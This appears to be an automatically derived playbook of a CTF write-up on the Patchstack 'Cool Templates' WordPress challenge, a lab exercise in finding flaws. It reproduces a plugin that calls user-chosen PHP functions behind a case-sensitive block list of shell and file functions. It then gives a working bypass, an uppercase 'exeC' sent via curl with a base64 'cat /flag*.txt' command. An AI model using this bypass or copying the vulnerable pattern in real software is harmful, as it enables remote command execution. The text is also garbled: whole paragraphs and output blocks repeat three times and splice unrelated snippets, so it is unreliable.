# Cool Templates

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-444926DAA6E82846`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-Alliance-CTF-S02E01/Cool-Templates/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Cool-Templates/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Patchstack Alliance CTF S 02 E 01
**Difficulty:** 

## Description

20 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

20 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Cool Templates and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

curl, file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with a plugin called custom-footer. Let's read this plugin's soruce code! In server-given/challenge-custom/custom-footer/custom-footer.php, it just has this simple wp_footer hook with callback function add_custom_footer: In this callback function, if our request parameter template and content

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.24|22:26:44(HKT)]
└> file attachment.zip
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.24|22:26:45(HKT)]
└> unzip attachment.zip
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh
  inflating: server-given/Makefile
   creating: server-given/challenge-custom/
   creating: server-given/challenge-custom/custom-footer/
  inflating: server-given/challenge-custom/custom-footer/custom-footer.php
 extracting: server-given/challenge-custom/flag.txt
   creating: server-given/docker/
   creating: server-given/docker/wordpress/
   creating: server-given/docker/wordpress/toolbox/
  inflating: server-given/docker/wordpress/toolbox/Makefile
  inflating: server-given/docker/wordpress/toolbox/Dockerfile
  inflating: server-given/Dockerfile
  inflating: server-given/.env
  inflating: server-given/docker-compose.yml
```

**Expected:** [...]
$(WP_CLI) plugin activate custom-footer
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|15:22:43(HKT)]
└> curl --get http://localhost/
strlen
strcmp
strncmp
strcasecmp
strncasecmp
define
[...]
noindex
simpletext
bigtext
gradientfooter
...
[...]
COPY challenge-custom/flag.txt /flag-REDACTED.txt
RUN chmod 0444 /flag-REDACTED.txt
...
[...]
Array
[...]
...
class WP_HTML_Token {
    [...]
    public $bookmark_name = null;
    [...]
    public $on_destroy = null;
    [...]
    public function __destruct() {
        if ( is_callable( $this->on_destroy ) ) {
            call_user_func( $this->on_destroy, $this->bookmark_name );
        }
    }
}
...
class WP_HTML_Token {
    [...]
    public function __wakeup() {
        throw new \LogicException( __CLASS__ . ' should never be unserialized' );
    }
}
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|15:57:44(HKT)]
└> php -a                  
[...]
php > define('FOO', 'bar');
php > define('FOO', 'anything');
PHP Warning:  Constant FOO already defined in php shell code on line 1
...
E_ERROR = 1
E_WARNING = 2

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with a plugin called custom-footer. Let's read this plugin's soruce code! In server-given/challenge-custom/custom-footer/custom-footer.php, it just has this simple wp_footer hook with callback function add_custom_footer: In this callback function, if our request parameter template and content

```php
function add_custom_footer() {
    $blacklist = array("system", "passthru", "proc_open", "shell_exec", "include_once", "require", "require_once", "eval", "fopen",'fopen', 'tmpfile', 'bzopen', 'gzopen', 'chgrp', 'chmod', 'chown', 'copy', 'file_put_contents', 'lchgrp', 'lchown', 'link', 'mkdir', 'move_uploaded_file', 'rename', 'rmdir', 'symlink', 'tempnam', 'touch', 'unlink', 'imagepng', 'imagewbmp', 'image2wbmp', 'imagejpeg', 'imagexbm', 'imagegif', 'imagegd', 'imagegd2', 'iptcembed', 'ftp_get', 'ftp_nb_get', 'file_exists', 'file_get_contents', 'file', 'fileatime', 'filectime', 'filegroup', 'fileinode', 'filemtime', 'fileowner', 'fileperms', 'filesize', 'filetype', 'glob', 'is_dir', 'is_executable', 'is_file', 'is_link', 'is_readable', 'is_uploaded_file', 'is_writable', 'is_writeable', 'linkinfo', 'lstat', 'parse_ini_file', 'pathinfo', 'readfile', 'readlink', 'realpath', 'stat', 'gzfile', 'readgzfile', 'getimagesize', 'imagecreatefromgif', 'imagecreatefromjpeg', 'imagecreatefrompng', 'imagecreatefromwbmp', 'imagecreatefromxbm', 'imagecreatefromxpm', 'ftp_put', 'ftp_nb_put', 'exif_read_data', 'read_exif_data', 'exif_thumbnail', 'exif_imagetype', 'hash_file', 'hash_hmac_file', 'hash_update_file', 'md5_file', 'sha1_file', 'highlight_file', 'show_source', 'php_strip_whitespace', 'get_meta_tags', 'extract', 'parse_str', 'putenv', 'ini_set', 'mail', 'header', 'proc_nice', 'proc_terminate', 'proc_close', 'pfsockopen', 'fsockopen', 'apache_child_terminate', 'posix_kill', 'posix_mkfifo', 'posix_setpgid', 'posix_setsid', 'posix_setuid', 'phpinfo', 'posix_mkfifo', 'posix_getlogin', 'posix_ttyname', 'getenv', 'get_current_user', 'proc_get_status', 'get_cfg_var', 'disk_free_space', 'disk_total_space', 'diskfreespace', 'getcwd', 'getlastmo', 'getmygid', 'getmyinode', 'getmypid', 'getmyuid', 'create_function', 'exec', 'popen', 'proc_open', 'pcntl_exec');
    if (isset($_REQUEST['template']) && isset($_REQUEST['content'])) {
        $template = $_REQUEST['template'];
        $content = wp_unslash(urldecode(base64_decode($_REQUEST['content'])));
        if(preg_match('/^[a-zA-Z0-9]+$/', $template) && !in_array($template, $blacklist)) {
            $footer = $template($content);
            echo $footer;
        }
    }
}

add_action('wp_footer', 'add_custom_footer');
```

**Expected:** [...]
$(WP_CLI) plugin activate custom-footer
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|15:22:43(HKT)]
└> curl --get http://localhost/
strlen
strcmp
strncmp
strcasecmp
strncasecmp
define
[...]
noindex
simpletext
bigtext
gradientfooter
...
[...]
COPY challenge-custom/flag.txt /flag-REDACTED.txt
RUN chmod 0444 /flag-REDACTED.txt
...
[...]
Array
[...]
...
class WP_HTML_Token {
    [...]
    public $bookmark_name = null;
    [...]
    public $on_destroy = null;
    [...]
    public function __destruct() {
        if ( is_callable( $this->on_destroy ) ) {
            call_user_func( $this->on_destroy, $this->bookmark_name );
        }
    }
}
...
class WP_HTML_Token {
    [...]
    public function __wakeup() {
        throw new \LogicException( __CLASS__ . ' should never be unserialized' );
    }
}
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|15:57:44(HKT)]
└> php -a                  
[...]
php > define('FOO', 'bar');
php > define('FOO', 'anything');
PHP Warning:  Constant FOO already defined in php shell code on line 1
...
E_ERROR = 1
E_WARNING = 2

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with a plugin called custom-footer. Let's read this plugin's soruce code! In server-given/challenge-custom/custom-footer/custom-footer.php, it just has this simple wp_footer hook with callback function add_custom_footer: In this callback function, if our request parameter template and content

```php
// the following code is in the bottom of `custom-footer.php`
$blacklist = array("system", "passthru", "proc_open", "shell_exec", "include_once", "require", "require_once", "eval", "fopen",'fopen', 'tmpfile', 'bzopen', 'gzopen', 'chgrp', 'chmod', 'chown', 'copy', 'file_put_contents', 'lchgrp', 'lchown', 'link', 'mkdir', 'move_uploaded_file', 'rename', 'rmdir', 'symlink', 'tempnam', 'touch', 'unlink', 'imagepng', 'imagewbmp', 'image2wbmp', 'imagejpeg', 'imagexbm', 'imagegif', 'imagegd', 'imagegd2', 'iptcembed', 'ftp_get', 'ftp_nb_get', 'file_exists', 'file_get_contents', 'file', 'fileatime', 'filectime', 'filegroup', 'fileinode', 'filemtime', 'fileowner', 'fileperms', 'filesize', 'filetype', 'glob', 'is_dir', 'is_executable', 'is_file', 'is_link', 'is_readable', 'is_uploaded_file', 'is_writable', 'is_writeable', 'linkinfo', 'lstat', 'parse_ini_file', 'pathinfo', 'readfile', 'readlink', 'realpath', 'stat', 'gzfile', 'readgzfile', 'getimagesize', 'imagecreatefromgif', 'imagecreatefromjpeg', 'imagecreatefrompng', 'imagecreatefromwbmp', 'imagecreatefromxbm', 'imagecreatefromxpm', 'ftp_put', 'ftp_nb_put', 'exif_read_data', 'read_exif_data', 'exif_thumbnail', 'exif_imagetype', 'hash_file', 'hash_hmac_file', 'hash_update_file', 'md5_file', 'sha1_file', 'highlight_file', 'show_source', 'php_strip_whitespace', 'get_meta_tags', 'extract', 'parse_str', 'putenv', 'ini_set', 'mail', 'header', 'proc_nice', 'proc_terminate', 'proc_close', 'pfsockopen', 'fsockopen', 'apache_child_terminate', 'posix_kill', 'posix_mkfifo', 'posix_setpgid', 'posix_setsid', 'posix_setuid', 'phpinfo', 'posix_mkfifo', 'posix_getlogin', 'posix_ttyname', 'getenv', 'get_current_user', 'proc_get_status', 'get_cfg_var', 'disk_free_space', 'disk_total_space', 'diskfreespace', 'getcwd', 'getlastmo', 'getmygid', 'getmyinode', 'getmypid', 'getmyuid', 'create_function', 'exec', 'popen', 'proc_open', 'pcntl_exec');

$functions = get_defined_functions();
foreach($functions as $function) {
    foreach($function as $functionName) {
        $isAlphanumericFunctionName = preg_match('/^[a-zA-Z0-9]+$/', $functionName);
        $isFunctionNameInBlacklistedArray = in_array($functionName, $blacklist);
    
        if ($isAlphanumericFunctionName === 0 || $isFunctionNameInBlacklistedArray === true) {
            continue;
        }

        echo "$functionName\n";
    }
}
```

**Expected:** [...]
$(WP_CLI) plugin activate custom-footer
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|15:22:43(HKT)]
└> curl --get http://localhost/
strlen
strcmp
strncmp
strcasecmp
strncasecmp
define
[...]
noindex
simpletext
bigtext
gradientfooter
...
[...]
COPY challenge-custom/flag.txt /flag-REDACTED.txt
RUN chmod 0444 /flag-REDACTED.txt
...
[...]
Array
[...]
...
class WP_HTML_Token {
    [...]
    public $bookmark_name = null;
    [...]
    public $on_destroy = null;
    [...]
    public function __destruct() {
        if ( is_callable( $this->on_destroy ) ) {
            call_user_func( $this->on_destroy, $this->bookmark_name );
        }
    }
}
...
class WP_HTML_Token {
    [...]
    public function __wakeup() {
        throw new \LogicException( __CLASS__ . ' should never be unserialized' );
    }
}
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|15:57:44(HKT)]
└> php -a                  
[...]
php > define('FOO', 'bar');
php > define('FOO', 'anything');
PHP Warning:  Constant FOO already defined in php shell code on line 1
...
E_ERROR = 1
E_WARNING = 2

### exploitation: Exploitation

Since the blacklisted functions check didn't convert our function name ($template) to lower-case characters, maybe we can leverage upper-case characters to bypass the check? Oh my god, PHP, why?!?!? Anyways, we can now bypass the validations with just a simple upper-case characters trick. Therefore, to get the flag, we can send the following request: Flag: <REDACTED_FLAG>

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|16:37:35(HKT)]
└> php -a
[...]
php > echo exeC("whoami");
siunam
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Cool-Templates)-[2025.02.26|16:46:16(HKT)]
└> curl --get http://{target_ip}:9122/ --data "template=exeC&content=$(echo 'cat /flag*.txt' | base64)"
[...]
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-Alliance-CTF-S02E01/Cool-Templates/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Cool-Templates/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
